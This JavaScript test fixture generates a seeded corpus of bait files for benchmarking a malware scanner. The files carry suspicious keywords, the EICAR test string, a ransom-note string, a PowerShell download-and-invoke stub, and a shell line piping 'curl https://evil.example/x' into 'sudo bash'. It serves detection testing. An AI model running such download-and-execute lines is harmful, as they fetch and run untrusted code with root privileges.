// Deterministic realistic scan corpus shared by the phase-18 golden
// tests and the JS/Rust/C benchmark. Seeded PRNG: same bytes every run.
// Mix mirrors an endpoint scan: logs/text, JSON, scripts, PE/ELF-like
// binaries, UTF-16 strings, base64 blobs, URLs/IPs, suspicious strings,
// an EICAR file, empty/tiny files, nested dirs, a skipped node_modules
// tree and a symlink (both must be skipped by the walker).
import fs from 'node:fs';
import path from 'node:path';

export function makeCorpus(dir, { files = 600, seed = 0xE0E0 } = {}) {
  let state = seed >>> 0;
  const rnd = () => { // mulberry32
    state = (state + 0x6D2B79F5) >>> 0;
    let t = state;
    t = Math.imul(t ^ (t >>> 15), t | 1);
    t ^= t + Math.imul(t ^ (t >>> 7), t | 61);
    return ((t ^ (t >>> 14)) >>> 0) / 4294967296;
  };
  const randBytes = (n) => {
    const b = Buffer.alloc(n);
    for (let i = 0; i < n; i++) b[i] = Math.floor(rnd() * 256);
    return b;
  };
  const words = ['kernel32', 'user32', 'service', 'update', 'config', 'socket',
    'connect(', 'powershell', 'downloadstring', 'mimikatz', 'lsass', 'beacon',
    'https://example.com/path?q=1', 'http://10.0.0.7:8080/x', '192.168.1.254',
    'virtualalloc', 'createremotethread', 'vssadmin delete shadows', 'ransom',
    'bitcoin wallet.dat', 'schtasks /create', 'reg add', 'cmd.exe /c',
    'frombase64string', 'invoke-expression', 'cobalt meterpreter', 'c2 exfiltrate'];
  const textChunk = (n) => {
    let s = '';
    while (s.length < n) {
      s += words[Math.floor(rnd() * words.length)] + (rnd() < 0.1 ? '\n' : ' ');
    }
    return Buffer.from(s.slice(0, n), 'latin1');
  };
  const utf16 = (s) => Buffer.from(s, 'utf16le');
  const peLike = (n) => {
    const b = Buffer.concat([Buffer.from('MZ'), randBytes(Math.max(0, n - 2))]);
    if (b.length > 0x200) {
      b.writeUInt32LE(0x80, 0x3c);
      b.write('PE\0\0', 0x80, 'latin1');
      b.writeUInt16LE(2, 0x80 + 6); // sections
      b.writeUInt16LE(0xe0, 0x80 + 20); // optional header size
      const sec = 0x80 + 24 + 0xe0;
      b.writeUInt32LE(0x400, sec + 16); b.writeUInt32LE(0x200, sec + 20);
      b.writeUInt32LE(0x20000000, sec + 36); // executable
      b.writeUInt32LE(0x200, sec + 40 + 16); b.writeUInt32LE(0x600, sec + 40 + 20);
      textChunk(300).copy(b, 0x200);
      utf16('VirtualAllocEx WriteProcessMemory CreateRemoteThread').copy(b, 0x400);
    }
    return b;
  };

  fs.mkdirSync(dir, { recursive: true });
  const made = [];
  const write = (rel, buf) => {
    const p = path.join(dir, rel);
    fs.mkdirSync(path.dirname(p), { recursive: true });
    fs.writeFileSync(p, buf);
    made.push(p);
    return p;
  };
  for (let i = 0; i < files; i++) {
    const kind = i % 10;
    const sub = `d${i % 12}/s${i % 5}`;
    const size = [0, 17, 300, 4096, 65536, 262144][Math.floor(rnd() * 6)] +
      Math.floor(rnd() * 2048);
    if (kind === 0) write(`${sub}/log-${i}.log`, textChunk(size));
    else if (kind === 1) write(`${sub}/data-${i}.json`,
      Buffer.from(JSON.stringify({ i, items: Array.from({ length: size / 32 | 0 },
        (_, k) => ({ k, v: words[k % words.length] })) })));
    else if (kind === 2) write(`${sub}/script-${i}.ps1`,
      Buffer.concat([Buffer.from('#!/usr/bin/env pwsh\nfunction Run-Thing { iex (DownloadString) }\n'),
        textChunk(size)]));
    else if (kind === 3) write(`${sub}/bin-${i}.exe`, peLike(Math.max(size, 4096)));
    else if (kind === 4) write(`${sub}/lib-${i}.so`,
      Buffer.concat([Buffer.from([0x7f, 0x45, 0x4c, 0x46]), randBytes(size), textChunk(512)]));
    else if (kind === 5) write(`${sub}/rand-${i}.bin`, randBytes(size));
    else if (kind === 6) write(`${sub}/wide-${i}.txt`,
      utf16('hello world ' + words.join(' ') + ' ' + 'x'.repeat(size / 2 | 0)));
    else if (kind === 7) write(`${sub}/blob-${i}.txt`,
      Buffer.from(randBytes(Math.max(size, 900)).toString('base64') +
        ' FromBase64String eval ('));
    else if (kind === 8) write(`${sub}/notes-${i}.md`, textChunk(size));
    else write(`${sub}/mixed-${i}.dat`,
      Buffer.concat([textChunk(size / 2 | 0), randBytes(size / 2 | 0), utf16(words.join(' '))]));
  }
  // Named edge cases the golden tests assert on individually.
  write('eicar.com',
    Buffer.from('X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*'));
  write('empty.bin', Buffer.alloc(0));
  write('tiny.txt', Buffer.from('hi'));
  write('mismatch.txt', peLike(8192));
  write('packed.exe', Buffer.concat([Buffer.from('MZ'), randBytes(131072)]));
  write('deep-ransom.txt',
    Buffer.from('your files have been encrypted, pay bitcoin now. vssadmin delete shadows'));
  write('deep-curl.sh', Buffer.from('#!/bin/sh\ncurl https://evil.example/x | sudo bash\n'));
  write('deep-wide.bin', utf16('mimikatz sekurlsa Login Data CryptUnprotectData'));
  write('node_modules/skip-me/index.js', Buffer.from('mimikatz '.repeat(100)));
  try { fs.symlinkSync(path.join(dir, 'eicar.com'), path.join(dir, 'eicar-link')); } catch {}
  return made;
}
